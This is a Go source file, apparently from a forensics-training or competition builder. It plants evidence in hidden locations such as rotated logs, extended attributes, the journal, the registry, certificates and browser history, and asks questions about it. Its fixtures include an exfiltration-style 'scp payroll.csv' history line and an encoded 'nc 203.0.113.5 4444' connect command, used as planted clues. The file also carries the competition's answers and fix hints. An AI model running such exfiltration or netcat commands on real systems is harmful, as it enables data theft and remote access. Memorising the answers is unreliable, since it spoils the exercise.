package checks

import (
	"bytes"
	"compress/gzip"
	"crypto/ed25519"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/pem"
	"math/big"
	"strings"
	"time"

	"bluefire/internal/check"
	"bluefire/internal/host"
)

// forensics.evidence asks a question whose answer sits in a place a quick
// look misses: a rotated, compressed log; an extended attribute; the system
// log or journal; another account's shell history; a registry value; the
// subject of a certificate file. The build clears histories, rotated logs and
// the journal at the end, so the evidence is planted again after that cleanup.

var evidenceStores = []string{"file", "gzip", "xattr", "syslog", "registry", "cert", "sqlite"}

type evidence struct {
	forensic
	store, path, name, content, cover string
	owner                             string
}

func (m *evidence) Describe() Desc {
	d := m.forensic.Describe()
	switch m.store {
	case "file", "gzip", "cert", "sqlite":
		d.Changes = append(d.Changes, "write the evidence ("+m.store+") to "+m.path)
	case "xattr":
		d.Changes = append(d.Changes, "set the extended attribute user."+m.name+" on "+m.path)
	case "syslog":
		d.Changes = append(d.Changes, "log a message tagged "+m.name+" to the system log (journal / syslog) after the build's log cleanup")
	case "registry":
		d.Changes = append(d.Changes, "set "+m.path+`\`+m.name)
	}
	return d
}

func (m *evidence) data(c *Ctx) ([]byte, error) {
	switch m.store {
	case "gzip":
		var b bytes.Buffer
		zw := gzip.NewWriter(&b)
		zw.Name = strings.TrimSuffix(base(strings.ReplaceAll(m.path, `\`, "/")), ".gz")
		zw.ModTime = time.Date(2026, 3, 14, 6, 25, 0, 0, time.UTC)
		zw.Write([]byte(m.content))
		zw.Close()
		return b.Bytes(), nil
	case "cert":
		return evidenceCert(c, m.content)
	case "sqlite":
		return sqliteHistory(m.path, m.content)
	}
	return []byte(m.content), nil
}

// evidenceCert makes a self-signed certificate whose subject is spec
// ("CN=…, O=…, OU=…"). The key comes from the check's random stream, so a
// rebuild with the same seed writes the same certificate.
func evidenceCert(c *Ctx, spec string) ([]byte, error) {
	var subj pkix.Name
	for _, part := range strings.Split(spec, ",") {
		k, v, ok := strings.Cut(strings.TrimSpace(part), "=")
		if !ok {
			continue
		}
		v = strings.TrimSpace(v)
		switch strings.ToUpper(strings.TrimSpace(k)) {
		case "CN":
			subj.CommonName = v
		case "O":
			subj.Organization = append(subj.Organization, v)
		case "OU":
			subj.OrganizationalUnit = append(subj.OrganizationalUnit, v)
		case "L":
			subj.Locality = append(subj.Locality, v)
		case "C":
			subj.Country = append(subj.Country, v)
		}
	}
	seed := make([]byte, ed25519.SeedSize)
	serial := big.NewInt(4096)
	if c.Rand != nil {
		copy(seed, c.Rand.Bytes(ed25519.SeedSize))
		serial = new(big.Int).SetBytes(c.Rand.Bytes(8))
	}
	key := ed25519.NewKeyFromSeed(seed)
	tpl := &x509.Certificate{SerialNumber: serial, Subject: subj, Issuer: subj,
		NotBefore: time.Date(2025, 9, 1, 0, 0, 0, 0, time.UTC), NotAfter: time.Date(2035, 9, 1, 0, 0, 0, 0, time.UTC),
		KeyUsage: x509.KeyUsageCertSign | x509.KeyUsageDigitalSignature, IsCA: true, BasicConstraintsValid: true}
	der, err := x509.CreateCertificate(nil, tpl, tpl, key.Public(), key)
	if err != nil {
		return nil, err
	}
	return pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: der}), nil
}

func (m *evidence) Inject(c *Ctx) error {
	p := expandHome(c.Host, m.f, m.path)
	switch m.store {
	case "file", "gzip", "cert", "sqlite":
		b, err := m.data(c)
		if err != nil {
			return err
		}
		mode := uint32(0o644)
		if m.store == "file" && strings.Contains(p, "history") {
			mode = 0o600
		}
		owner := m.owner
		if owner == "" {
			owner = ownerOfPath(c.Host, p)
		}
		if err := plantFile(c, "ev", p, b, mode, owner); err != nil {
			return err
		}
		c.Stash["ev.data"] = string(b)
		c.Stash["ev.mode"] = "600"
		if mode == 0o644 {
			c.Stash["ev.mode"] = "644"
		}
		c.Stash["ev.owner"] = owner
	case "xattr":
		if !host.Exists(c.Host, p) {
			if err := plantFile(c, "ev", p, []byte(m.cover), 0o644, ownerOfPath(c.Host, p)); err != nil {
				return err
			}
		}
		k := p + "\x00" + m.name
		if v, err := c.Host.PolicyGet("xattr", k); err == nil {
			return ev2("%s already carries user.%s (%q)", p, m.name, v)
		}
		if err := c.Host.PolicySet("xattr", k, m.content); err != nil {
			return ev2("cannot set user.%s on %s: %v", m.name, p, err)
		}
		c.Stash["xattr"] = k
	case "syslog":
		if err := m.log(c); err != nil {
			return err
		}
	case "registry":
		if v, ok, _ := c.Host.RegGet(m.path, m.name); ok {
			c.Stash["reg.was"] = v
		}
		if err := c.Host.RegSet(m.path, m.name, "REG_SZ", m.content); err != nil {
			return err
		}
		c.Stash["reg"] = "1"
	}
	return m.forensic.Inject(c)
}

func (m *evidence) log(c *Ctx) error {
	if m.content == "" {
		return nil
	}
	if _, code, err := c.Host.Run("logger", "-t", m.name, "-p", "auth.notice", m.content); err != nil || code != 0 {
		return ev2("logger failed (exit %d): %v", code, err)
	}
	return nil
}

// AfterCleanup writes the evidence again: the build's last step removes shell
// histories, rotated logs and the journal so they do not give answers away.
func (m *evidence) AfterCleanup(c *Ctx) error {
	switch m.store {
	case "syslog":
		return m.log(c)
	case "file", "gzip", "cert", "sqlite":
		p, data := c.Stash["ev.path"], c.Stash["ev.data"]
		if p == "" || host.ReadString(c.Host, p) == data {
			return nil
		}
		mode := uint32(0o644)
		if c.Stash["ev.mode"] == "600" {
			mode = 0o600
		}
		if err := c.Host.WriteFile(p, []byte(data), mode); err != nil {
			return err
		}
		if o := c.Stash["ev.owner"]; o != "" {
			g := o
			if c.Host.OS() == "windows" {
				g = ""
			}
			c.Host.Chown(p, o, g)
		}
	}
	return nil
}

func (m *evidence) Revert(c *Ctx) error {
	if k := c.Stash["xattr"]; k != "" {
		if host.Exists(c.Host, k[:strings.Index(k, "\x00")]) {
			if err := c.Host.PolicySet("xattr", k, ""); err != nil {
				return err
			}
		}
		delete(c.Stash, "xattr")
	}
	if c.Stash["reg"] != "" {
		if w, ok := c.Stash["reg.was"]; ok {
			c.Host.RegSet(m.path, m.name, "REG_SZ", w)
		} else if err := c.Host.RegDel(m.path, m.name); err != nil {
			return err
		}
		delete(c.Stash, "reg")
	}
	if p := c.Stash["ev.path"]; p != "" && !host.Exists(c.Host, p) {
		delete(c.Stash, "ev.path") // already gone (the competitor cleaned up)
	}
	return m.forensic.Revert(c)
}

func init() {
	num := check.Param{Name: "number", Kind: "int", Help: "Question number (assigned automatically in file order when omitted)."}
	check.Register(&check.Type{
		Name: "forensics.evidence", Category: "Forensics", OS: allOS,
		Summary: "Plants evidence somewhere a quick look misses (a compressed rotated log, an extended attribute, the system log or journal, another account's shell history, a registry value, a certificate's subject) and asks a question it answers. Evidence the build's cleanup would remove is planted again after it.",
		Params: []check.Param{num, {Name: "question", Kind: "text", Required: true, Help: "Question text; hint at where to look without naming the answer."},
			{Name: "answers", Kind: "list", Required: true, Help: "Accepted answers (use ${vars} so they follow the seed)."},
			{Name: "store", Kind: "enum", Enum: evidenceStores, Required: true, Help: "file: plain file (shell histories, notes); gzip: gzip-compressed file (rotated log); xattr: extended attribute user.<name> on path (Linux/FreeBSD); syslog: a message tagged <name> in the journal / system log (Linux/FreeBSD); registry: REG_SZ value <name> under key path (Windows, HKLM\\ or HKU\\.DEFAULT\\); cert: PEM certificate at path whose subject is content (\"CN=…, O=…, OU=…\"); sqlite: browser history database at path (a file named History is Chrome/Edge's, anything else Firefox's places.sqlite), one visit per content line: \"url | title | 2026-03-02T22:41:00Z\"."},
			str("path", "File (~user/… allowed), or registry key for store registry.", false),
			str("name", "Attribute name (xattr), syslog tag (syslog) or value name (registry).", false),
			{Name: "content", Kind: "text", Required: true, Help: "The evidence; it must contain the answer (use ${vars}). It may encode parts with markers: {{b64:…}}, {{psenc:…}} (PowerShell -EncodedCommand), {{hex:…}}, {{rot13:…}}, {{url:…}} (percent-encoded), {{epoch:RFC3339}}, {{filetime:RFC3339}}, {{cpassword:…}} (Group Policy Preferences)."},
			{Name: "cover", Kind: "text", Default: "Quarterly figures attached.\n", Help: "xattr only: content of the file if it has to be created."},
			str("owner", "Owner of a planted file (default: whoever's home it is in).", false)},
		Validate: func(p P, f *Facts) []string {
			var out []string
			st := p.Str("store")
			if len(p.List("answers")) == 0 {
				out = append(out, "a forensics question needs at least one accepted answer")
			}
			switch st {
			case "xattr", "syslog":
				if f.OS == "windows" {
					out = append(out, "store "+st+" is for Linux and FreeBSD (Windows: use forensics.ads or forensics.eventlog)")
				}
			case "registry":
				if f.OS != "windows" {
					out = append(out, "store registry is for Windows")
				}
				if k := strings.ToUpper(p.Str("path")); !strings.HasPrefix(k, `HKLM\`) && !strings.HasPrefix(k, `HKU\.DEFAULT\`) {
					out = append(out, `store registry needs a path under HKLM\ or HKU\.DEFAULT\`)
				}
			}
			out = append(out, markerErrors(p.Str("content"))...)
			if st == "sqlite" {
				if _, err := sqliteHistory(p.Str("path"), renderMarkers(p.Str("content"))); err != nil {
					out = append(out, err.Error())
				}
			}
			if st != "syslog" && p.Str("path") == "" {
				out = append(out, "store "+st+" needs a path")
			}
			if (st == "xattr" || st == "syslog" || st == "registry") && p.Str("name") == "" {
				out = append(out, "store "+st+" needs a name")
			}
			if st == "xattr" && strings.ContainsAny(p.Str("name"), " /\x00") {
				out = append(out, "xattr name must be a plain word (it becomes user.<name>)")
			}
			return out
		},
		New: func(p P, f *Facts) check.Module {
			return &evidence{forensic: forensic{n: max(p.Int("number"), 1), question: p.Str("question"), answers: p.List("answers"), hashes: hashList(p), f: f,
				fix: evidenceFix(p.Str("store"))},
				store: p.Str("store"), path: p.Str("path"), name: p.Str("name"), content: renderMarkers(p.Str("content")), cover: p.Str("cover"), owner: p.Str("owner")}
		},
		Seal: func(p P) P { return sealAnswers(p.Str("question"), p.List("answers"), p, "content") },
		Fixtures: []check.Fixture{
			{Name: "history", OS: "linux", Params: P{"number": 4, "question": "Which host did mina copy the payroll export to?", "answers": []any{"203.0.113.9"},
				"store": "file", "path": "~mina/.bash_history", "content": "ls\nscp payroll.csv backup@203.0.113.9:/tmp/\nexit\n"}, Fix: answerFile(4, "203.0.113.9")},
			{Name: "gzip-win", OS: "windows", Params: P{"number": 5, "question": "Which account logged in at 03:12?", "answers": []any{"tobias"},
				"store": "gzip", "path": `C:\ProgramData\Relay\logs\relay-0314.log.gz`, "content": "03:12:01 logon tobias\r\n"}, Fix: answerFile(5, "tobias")},
			{Name: "gzip-bsd", OS: "freebsd", Params: P{"number": 5, "question": "Which account logged in at 03:12?", "answers": []any{"tobias"},
				"store": "gzip", "path": "/var/log/auth.log.3.gz", "content": "Mar 14 03:12:01 host sshd[811]: Accepted password for tobias\n"}, Fix: answerFile(5, "tobias")},
			{Name: "gzip", OS: "linux", Params: P{"number": 5, "question": "Which account logged in at 03:12?", "answers": []any{"tobias"},
				"store": "gzip", "path": "/var/log/auth.log.3.gz", "content": "Mar 14 03:12:01 host sshd[811]: Accepted password for tobias\n"}, Fix: answerFile(5, "tobias")},
			{Name: "xattr", OS: "linux", Params: P{"number": 6, "question": "What is the hidden note on the report?", "answers": []any{"owl"},
				"store": "xattr", "path": "~/Documents/q3.txt", "name": "note", "content": "codeword owl"}, Fix: answerFile(6, "owl")},
			{Name: "xattr", OS: "freebsd", Params: P{"number": 6, "question": "What is the hidden note on the report?", "answers": []any{"owl"},
				"store": "xattr", "path": "~/Documents/q3.txt", "name": "note", "content": "codeword owl"}, Fix: answerFile(6, "owl")},
			{Name: "syslog", OS: "linux", Params: P{"number": 7, "question": "What did the updater log?", "answers": []any{"lantern"},
				"store": "syslog", "name": "pkg-sync", "content": "staging token lantern"}, Fix: answerFile(7, "lantern")},
			{Name: "syslog", OS: "freebsd", Params: P{"number": 7, "question": "What did the updater log?", "answers": []any{"lantern"},
				"store": "syslog", "name": "pkg-sync", "content": "staging token lantern"}, Fix: answerFile(7, "lantern")},
			{Name: "registry", OS: "windows", Params: P{"number": 8, "question": "What is the relay's name?", "answers": []any{"heron"},
				"store": "registry", "path": `HKU\.DEFAULT\Software\Kestrel`, "name": "Relay", "content": "heron"}, Fix: answerFile(8, "heron")},
			{Name: "cert", Params: P{"number": 9, "question": "Which organizational unit issued the certificate?", "answers": []any{"Night Ops"},
				"store": "cert", "path": "~/Documents/vpn-ca.pem", "content": "CN=Gateway Root, O=Example Relay, OU=Night Ops"}, Fix: answerFile(9, "night ops")},
			{Name: "sqlite", Params: P{"number": 10, "question": "Which paste site was visited?", "answers": []any{"pastebay.example"},
				"store": "sqlite", "path": "~/Documents/old-profile/places.sqlite", "content": "https://pastebay.example/raw/k3 | notes | 2026-03-02T22:41:00Z\nhttps://example.org/ | home | 2026-03-01T08:00:00Z\n"}, Fix: answerFile(10, "pastebay.example")},
			{Name: "encoded", Params: P{"number": 11, "question": "Where does the encoded command connect?", "answers": []any{"203.0.113.5"},
				"store": "file", "path": "~/Documents/job.txt", "content": "run: {{b64:nc 203.0.113.5 4444}} at {{epoch:2026-03-02T03:14:00Z}}\n"}, Fix: answerFile(11, "203.0.113.5")},
		},
	})
}

func evidenceFix(store string) string {
	switch store {
	case "gzip":
		return "The answer is in a rotated, compressed log: `zcat`/`zgrep` it (Windows: 7-Zip)."
	case "xattr":
		return "The answer is in an extended attribute: `getfattr -d <file>` (Linux, package attr) or `lsextattr user <file>` / `getextattr user <name> <file>` (FreeBSD)."
	case "syslog":
		return "The answer was logged to the system log: `journalctl -t <tag>` (Linux) or /var/log/messages (FreeBSD)."
	case "registry":
		return "The answer is in a registry value: regedit or `reg query`."
	case "sqlite":
		return "The answer is in a browser history database: open it with `sqlite3 <file> 'select url, title from moz_places'` (Chrome/Edge: table urls), DB Browser for SQLite, or just `strings`."
	case "cert":
		return "The answer is in the certificate's subject: `openssl x509 -in <file> -noout -subject` (Windows: double-click the file, or `certutil -dump`)."
	}
	return "The answer is in the planted file (shell histories are hidden dot files: `ls -a`, `cat ~user/.bash_history`; PowerShell keeps its history in AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine)."
}
